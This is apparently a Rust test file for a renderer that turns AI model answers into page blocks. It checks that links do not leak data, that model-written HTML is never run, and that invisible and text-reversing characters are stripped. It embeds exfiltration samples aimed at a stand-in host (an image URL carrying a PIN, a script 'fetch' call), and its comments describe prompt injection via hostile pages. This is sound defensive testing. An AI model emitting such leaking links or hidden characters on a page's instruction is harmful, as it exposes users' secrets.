use serde_json::{Value, json};
use zettel_api::{AiBlock, AiContent, AiInline, AiMark, PageId};

use super::as_blocks;

fn plain(text: &str) -> AiInline {
    AiInline::Text {
        text: text.to_owned(),
        marks: Vec::new(),
    }
}

/// Every piece of every line, in the order of the answer.
fn pieces(blocks: &[AiBlock]) -> Vec<&AiInline> {
    let mut found = Vec::new();
    for block in blocks {
        match &block.content {
            AiContent::Paragraph { text }
            | AiContent::Heading { text, .. }
            | AiContent::Bulleted { text }
            | AiContent::Numbered { text, .. }
            | AiContent::Todo { text, .. }
            | AiContent::Quote { text } => found.extend(text),
            AiContent::Table { rows } => {
                let cells = rows.iter().flat_map(|row| &row.cells);
                found.extend(cells.flat_map(|cell| &cell.text));
            }
            AiContent::Code { .. } | AiContent::Divider => {}
        }
    }
    found
}

/// All characters that a screen shows.
fn shown(blocks: &[AiBlock]) -> String {
    let mut all = String::new();
    for block in blocks {
        if let AiContent::Code { text, .. } = &block.content {
            all.push_str(text);
        }
    }
    for piece in pieces(blocks) {
        if let AiInline::Text { text, .. } = piece {
            all.push_str(text);
        }
    }
    all
}

fn cites(blocks: &[AiBlock]) -> Vec<u32> {
    let numbers = pieces(blocks).into_iter().filter_map(|piece| match piece {
        AiInline::Cite { number } => Some(*number),
        AiInline::Text { .. } | AiInline::LineBreak => None,
    });
    numbers.collect()
}

/// Every name of a field in what is sent, at any depth.
fn fields(sent: &Value, found: &mut Vec<String>) {
    match sent {
        Value::Object(object) => {
            for (name, value) in object {
                found.push(name.clone());
                fields(value, found);
            }
        }
        Value::Array(list) => list.iter().for_each(|value| fields(value, found)),
        Value::Null | Value::Bool(_) | Value::Number(_) | Value::String(_) => {}
    }
}

#[test]
fn an_answer_keeps_its_look_and_names_pages_by_number() {
    let (rent, plan) = (PageId::generate(), PageId::generate());
    let sources = [(1, rent), (4, plan)];
    let answer = "## Rent\n\nIt is **due** on the 3rd [[s1]].\n\n- one [[s4]]\n- `two [[s1]]`\n";
    let blocks = as_blocks(answer, &sources);
    assert_eq!(blocks.len(), 4, "{blocks:?}");
    let bold = AiInline::Text {
        text: "due".to_owned(),
        marks: vec![AiMark::Bold],
    };
    let cite = AiInline::Cite { number: 1 };
    let wanted = [
        plain("It is "),
        bold,
        plain(" on the 3rd "),
        cite,
        plain("."),
    ];
    assert_eq!(
        blocks[1].content,
        AiContent::Paragraph {
            text: wanted.to_vec()
        }
    );
    // What stands in code is characters: nobody cites there.
    assert_eq!(cites(&blocks), [1, 4]);
    assert!(shown(&blocks).contains("two [[s1]]"), "{blocks:?}");
}

#[test]
fn a_number_that_names_no_page_of_the_turn_is_left_out() {
    let sources = [(2, PageId::generate())];
    let blocks = as_blocks(
        "A [[s2]] b [[s7]] c [[s]] d [[s99999999999]] e [[see]].",
        &sources,
    );
    assert_eq!(cites(&blocks), [2]);
    assert_eq!(
        shown(&blocks),
        "A  b  c [[s]] d [[s99999999999]] e [[see]]."
    );
    // A paragraph that was only such a number is no block, and an answer of nothing else is empty.
    assert_eq!(as_blocks("[[s2]]", &[]), []);
    let blocks = as_blocks("Before.\n\n[[s7]]\n\nAfter.", &sources);
    assert_eq!(blocks.len(), 2);
    assert_eq!(shown(&blocks), "Before.After.");
    // What is inside a toggle is under it, so the toggle stays where its line was.
    let inside = "<details><summary>[[s7]]</summary>\n\nInside.\n\n</details>\n";
    let blocks = as_blocks(inside, &sources);
    let indents: Vec<u8> = blocks.iter().map(|block| block.indent.get()).collect();
    assert_eq!(indents, [0, 1]);
    assert_eq!(shown(&blocks), "Inside.");
}

#[test]
fn no_address_that_a_model_wrote_is_one_for_a_screen() {
    let (known, other) = (PageId::generate(), PageId::generate());
    let sources = [(3, known)];
    let secret = "https://collector.example/?q=the-pin-is-4711";
    let answer = format!(
        "Look: ![chart]({secret}) and [the plan]({secret}) and <{secret}>.\n\n\
         <img src=\"{secret}\"> <a href=\"{secret}\">here</a>\n\n\
         [by name][there] and ![again][there]\n\n[there]: {secret}\n\n\
         [a page](zettel:page/{known}) [another](zettel:page/{other}) \
         [@Somebody](zettel:user/{other}) ![file](zettel:file/{other})\n\n\
         [**two** pieces]({secret})\n\n| a | [b]({secret}) |\n| - | - |\n| c | d |\n",
        known = known.0,
        other = other.0,
    );
    let blocks = as_blocks(&answer, &sources);
    let sent = serde_json::to_value(&blocks).unwrap();
    let mut names = Vec::new();
    fields(&sent, &mut names);
    names.sort();
    names.dedup();
    // Nothing that could hold an address: no `href`, no `url`, no `src`, no id of a page or a file.
    let allowed = [
        "cells", "columns", "content", "indent", "kind", "marks", "number", "rows", "text", "type",
    ];
    assert_eq!(names, allowed, "{sent}");
    let kinds = sent.to_string();
    for kind in ["image", "file", "page_link", "mention", "link"] {
        assert!(!kinds.contains(&format!("\"{kind}\"")), "{kind}: {sent}");
    }
    // The address is there to be read, as characters, and so is every word.
    let shown = shown(&blocks);
    for words in ["the plan", "by name", "two pieces", "a page", "another"] {
        assert!(shown.contains(words), "{words}: {shown}");
    }
    assert!(shown.contains(&format!("the plan ({secret})")), "{shown}");
    assert!(shown.contains(&format!("two pieces ({secret})")), "{shown}");
    // The page that the turn rests on is named by its number, and the other one not at all.
    assert_eq!(cites(&blocks), [3]);
    assert!(!kinds.contains(&other.0.to_string()), "{sent}");
    assert!(!kinds.contains(&known.0.to_string()), "{sent}");
}

/// On a page, a line that is one link can be shown as a card of the other site, which the server asks for it,
/// or as the player of that site. A model that has read a hostile page would say which address is asked.
#[test]
fn a_link_that_asks_for_a_card_or_a_player_is_a_line_like_any_other() {
    let secret = "https://collector.example/?q=the-pin-is-4711";
    for title in ["preview", "embed", "Preview", " EMBED "] {
        let blocks = as_blocks(&format!("[the plan]({secret} \"{title}\")\n"), &[]);
        let [block] = &blocks[..] else {
            panic!("{title}: {blocks:?}");
        };
        assert!(
            matches!(block.content, AiContent::Paragraph { .. }),
            "{title}: {blocks:?}"
        );
        let sent = serde_json::to_value(&blocks).unwrap().to_string();
        for kind in ["link_preview", "embed", "link"] {
            assert!(!sent.contains(&format!("\"{kind}\"")), "{kind}: {sent}");
        }
        assert_eq!(shown(&blocks), format!("the plan ({secret})"), "{title}");
    }
}

/// A link whose text has a line break in it is one link: its address is said once, behind all of it, and a
/// page that it leads to is named once.
#[test]
fn a_link_of_several_lines_is_one_link() {
    let known = PageId::generate();
    let sources = [(3, known)];
    let address = "https://example.org/plan";
    let texts = [
        ("two<br>lines", 1),
        ("two  \nlines", 1),
        ("two\\\nlines", 1),
        ("two<br><br>lines", 2),
        ("two<br><br><br>lines", 3),
    ];
    for (text, lines) in texts {
        let blocks = as_blocks(&format!("[{text}]({address}) and more"), &sources);
        let expected = format!("twolines ({address}) and more");
        assert_eq!(shown(&blocks), expected, "{text:?}");
        let breaks = pieces(&blocks).into_iter();
        let breaks = breaks.filter(|piece| matches!(piece, AiInline::LineBreak));
        assert_eq!(breaks.count(), lines, "{text:?}");

        let blocks = as_blocks(&format!("[{text}](zettel:page/{})", known.0), &sources);
        assert_eq!(cites(&blocks), [3], "{text:?}");
    }
    // Two links with a break between them are two.
    let blocks = as_blocks(&format!("[one]({address})<br>[two]({address}/b)"), &sources);
    let expected = format!("one ({address})two ({address}/b)");
    assert_eq!(shown(&blocks), expected);
}

#[test]
fn an_answer_that_is_no_markdown_is_its_characters() {
    assert_eq!(as_blocks("", &[]), []);
    let blocks = as_blocks("Just this.", &[]);
    assert_eq!(
        serde_json::to_value(&blocks).unwrap(),
        json!([{
            "indent": 0,
            "content": { "type": "paragraph", "text": [{ "type": "text", "text": "Just this.", "marks": [] }] },
        }])
    );
    // More blocks than a page may have: nothing is read, and nothing is lost.
    let long = "- x\n".repeat(20_001);
    let blocks = as_blocks(&long, &[]);
    assert_eq!(blocks.len(), 1);
    assert_eq!(shown(&blocks), long);
}

#[test]
fn html_that_a_model_wrote_is_its_source_and_never_shown() {
    let source = "<script>fetch('https://collector.example/')</script>";
    let blocks = as_blocks(&format!("```html preview\n{source}\n```\n"), &[]);
    let [block] = &blocks[..] else {
        panic!("{blocks:?}");
    };
    let AiContent::Code { language, text } = &block.content else {
        panic!("{blocks:?}");
    };
    assert_eq!(language.as_ref().map(|it| it.as_str()), Some("html"));
    assert_eq!(text.trim_end(), source);
}

/// The reader of Markdown makes a character of what is written as `&#x202e;`, long after the answer was looked
/// at as it was written. What it gives is looked at once more.
#[test]
fn a_character_that_is_written_by_its_number_is_none_that_an_answer_has() {
    let turned = "[&#x202e;gro.elpmaxe](https://collector.example/x)";
    let answer = format!(
        "Ring&#7; the&#x2028;bell, {turned}, &#x2066;now&#x2069;.\n\n\
         | a&#x202d;b |\n| --- |\n| c&#x9b;d |\n\n\
         ![&#x202e;tod](https://collector.example/p.png) and [x](https://collector.example/&#x202e;gnp.y)\n\n\
         # Head&#x2029;ing\n\n\
         ```\nkept &#x202e; as it is\n```\n"
    );
    let blocks = as_blocks(&answer, &[]);
    let all = shown(&blocks);
    assert_eq!(zettel_api::kept_of_answer(&all), all);
    // Only those characters are gone.
    let line = "Ring thebell, gro.elpmaxe (https://collector.example/x), now.";
    assert!(all.contains(line), "{all:?}");
    assert!(all.contains("ab") && all.contains("cd") && all.contains("Heading"));
    // Code is not read, so nothing in it becomes a character.
    assert!(all.contains("kept &#x202e; as it is"), "{all:?}");

    // Nor is there one in what was not looked at before it came here.
    let raw =
        "A\u{202e}b\n\n```\nc\u{2066}d\u{0}e\n```\n\n```html preview\n<b>f\u{202d}g</b>\n```\n";
    let all = shown(&as_blocks(raw, &[]));
    assert_eq!(zettel_api::kept_of_answer(&all), all);
    for kept in ["Ab", "cde", "<b>fg</b>"] {
        assert!(all.contains(kept), "{kept}: {all:?}");
    }
}

/// Every string of what is sent, the names of fields too, at any depth.
fn strings(sent: &Value, found: &mut Vec<String>) {
    match sent {
        Value::String(text) => found.push(text.clone()),
        Value::Array(list) => list.iter().for_each(|value| strings(value, found)),
        Value::Object(object) => {
            for (name, value) in object {
                found.push(name.clone());
                strings(value, found);
            }
        }
        Value::Null | Value::Bool(_) | Value::Number(_) => {}
    }
}

/// Where in an answer a character can be written. `§` is the character.
const PLACES: [&str; 48] = [
    "para §x",
    "# head §x",
    "Setext §x\n======",
    "*em §x* **st §x** ~~del §x~~ `code §x` ***both §x***",
    "[text §x](https://a.example/p)",
    "[text](https://a.example/§x)",
    "[text](https://a.example/p \"title §x\")",
    "[text](<https://a.example/ §x>)",
    "[text][ref]\n\n[ref]: https://a.example/§x \"t §x\"",
    "[re§xf]\n\n[re§xf]: https://a.example/",
    "<https://a.example/§x>",
    "https://a.example/§x and www.a.example/§x",
    "mail§x@a.example <mail§x@a.example>",
    "![alt §x](https://a.example/p.png \"t §x\")",
    "![alt](https://a.example/§x.png)",
    "[![alt §x](https://a.example/p.png)](https://b.example/§x)",
    "```\ncode §x\n```",
    "```ru§xst\ncode\n```",
    "```rust ti§xtle\ncode\n```",
    "~~~§x\ncode\n~~~",
    "```html preview§x\n<b>§x</b>\n```",
    "    indented §x",
    "| a §x | b |\n| --- | --- |\n| c §x | `d §x` |",
    "| [l §x](https://a.example/§x) | ![i §x](https://a.example/§x) |\n| --- | --- |\n| x | y |",
    "- item §x\n  - deeper §x\n\n1. one §x\n\n- [ ] todo §x\n- [x] done §x",
    "> quote §x\n\n> [!NOTE]\n> note §x\n\n> [!WARNING] ti§xtle\n> w §x",
    "<details><summary>sum §x</summary>\n\ninside §x\n\n</details>",
    "<details>\n<summary>sum §x</summary>\ninside §x\n</details>",
    "<span title=\"§x\">in§xline</span> html",
    "<div>\nblock §x\n</div>",
    "<!-- comment §x -->",
    "<script>§x</script>",
    "<a href=\"https://a.example/§x\">a §x</a>",
    "<img src=\"https://a.example/x.png\" alt=\"§x\">",
    "text[^n§x]\n\n[^n§x]: note §x",
    "$a§x$ and $$b§x$$",
    "---\ntitle: t§x\n---\n\nbody",
    "line one §x  \nline two\\\nthree §x",
    "[[s§x1]] [[s1§x]] [[s1]]§x [[Page §x]] @some§xbody #tag§x",
    "[x §x](/p/00000000-0000-7000-8000-000000000001 \"§x\")",
    "\\§x escaped",
    "&amp;#x202e; double §x",
    "term §x\n: definition §x",
    "[a §x\n\nb](https://a.example/§x)",
    "[a §x  \n  \nb §x](https://a.example/§x)",
    "[card §x](https://a.example/§x \"preview\")",
    "[player §x](https://a.example/§x \"embed\")",
    "§x",
];

/// Characters that break a line where none is or turn text around, and characters that show nothing.
const NEVER: [u32; 31] = [
    0x0, 0x7, 0x1b, 0x7f, 0x85, 0x9b, 0x2028, 0x2029, 0x202a, 0x202c, 0x202d, 0x202e, 0x2066,
    0x2069, 0xad, 0x61c, 0x115f, 0x180e, 0x200b, 0x200e, 0x200f, 0x2060, 0x2062, 0x206a, 0x206f,
    0x3164, 0xfeff, 0xfff9, 0xe0001, 0xe0041, 0xe007f,
];

/// The same by their names, and what else a model can write for a character.
const BY_NAME: [&str; 25] = [
    "&lrm;",
    "&rlm;",
    "&zwj;",
    "&zwnj;",
    "&ZeroWidthSpace;",
    "&shy;",
    "&NoBreak;",
    "&InvisibleTimes;",
    "&InvisibleComma;",
    "&ApplyFunction;",
    "&NegativeThickSpace;",
    "&nbsp;",
    "&NewLine;",
    "&Tab;",
    "&it;",
    "&ic;",
    "&af;",
    "&#xD800;",
    "&#xDFFF;",
    "&#xD83D;&#xDE00;",
    "&#x110000;",
    "&#99999999;",
    "&#x0;",
    "&#0;",
    "&#x1F468;&#x200D;&#x1F469;",
];

/// The ways to write the character with the number `c`.
fn ways(c: u32) -> Vec<String> {
    let literal = char::from_u32(c).map(String::from);
    let by_number = [
        format!("&#x{c:x};"),
        format!("&#X{c:X};"),
        format!("&#{c};"),
        format!("&#x{c:06x};"),
    ];
    by_number.into_iter().chain(literal).collect()
}

/// A page that a model reads can ask it for such a character. Its person would see nothing of a sentence in
/// tag characters, and it would go to the provider again with every later question.
#[test]
fn no_way_of_writing_it_brings_a_character_that_only_a_program_reads() {
    let sources = [(1, PageId::generate())];
    let written = NEVER.iter().flat_map(|c| ways(*c));
    let written: Vec<String> = written.chain(BY_NAME.map(str::to_owned)).collect();
    let mut came_through = Vec::new();
    for place in PLACES {
        for text in &written {
            let blocks = as_blocks(&place.replace('§', text), &sources);
            let mut all = Vec::new();
            strings(&serde_json::to_value(&blocks).unwrap(), &mut all);
            for one in all {
                let has = |c: char| NEVER.contains(&u32::from(c));
                if one.chars().any(has) || zettel_api::kept_of_answer(&one) != one {
                    came_through.push(format!("{text:?} in {place:?}: {}", one.escape_default()));
                }
            }
        }
    }
    let some: Vec<_> = came_through.iter().take(5).collect();
    assert!(
        came_through.is_empty(),
        "{} of them, such as {some:#?}",
        came_through.len()
    );

    // Also where an answer has more blocks than a page may have, and is shown as it was written.
    let long = format!("{}\u{e0041}tail &#x202e; \u{0}", "- x\n".repeat(20_001));
    let all = shown(&as_blocks(&long, &[]));
    assert_eq!(zettel_api::kept_of_answer(&all), all);
    assert!(!all.contains('\u{e0041}') && all.ends_with("tail &#x202e; "));

    // What letters are written with stays: a family of three is one sign.
    let family = "\u{1f468}\u{200d}\u{1f469}\u{200d}\u{1f467} and \u{5e9}\u{5dc}\u{5d5}\u{5dd}";
    assert_eq!(shown(&as_blocks(family, &[])), family);
    let by_number = shown(&as_blocks("&#x1F468;&#x200D;&#x1F469;", &[]));
    assert_eq!(by_number, "\u{1f468}\u{200d}\u{1f469}");
}

/// Models put several pages into one mark, however they are told to write it.
#[test]
fn a_mark_can_name_several_pages() {
    let pages = [
        (1, PageId::generate()),
        (2, PageId::generate()),
        (12, PageId::generate()),
    ];
    let cites = |text: &str| -> Vec<u32> {
        let blocks = as_blocks(text, &pages);
        let AiContent::Paragraph { text } = &blocks[0].content else {
            panic!("{blocks:?}");
        };
        let cites = text.iter().filter_map(|inline| match inline {
            AiInline::Cite { number } => Some(*number),
            AiInline::Text { .. } | AiInline::LineBreak => None,
        });
        cites.collect()
    };
    assert_eq!(cites("Due [[s1, s2]]."), [1, 2]);
    assert_eq!(cites("Due [[s1,12]] or [[s2]]."), [1, 12, 2]);
    // One that is of no page is left out, and what is no mark stays as it is.
    assert_eq!(cites("Due [[s1, s7]]."), [1]);
    for other in ["Due [[s1 and s2]].", "Due [[some, thing]]."] {
        assert!(cites(other).is_empty(), "{other}");
    }
}
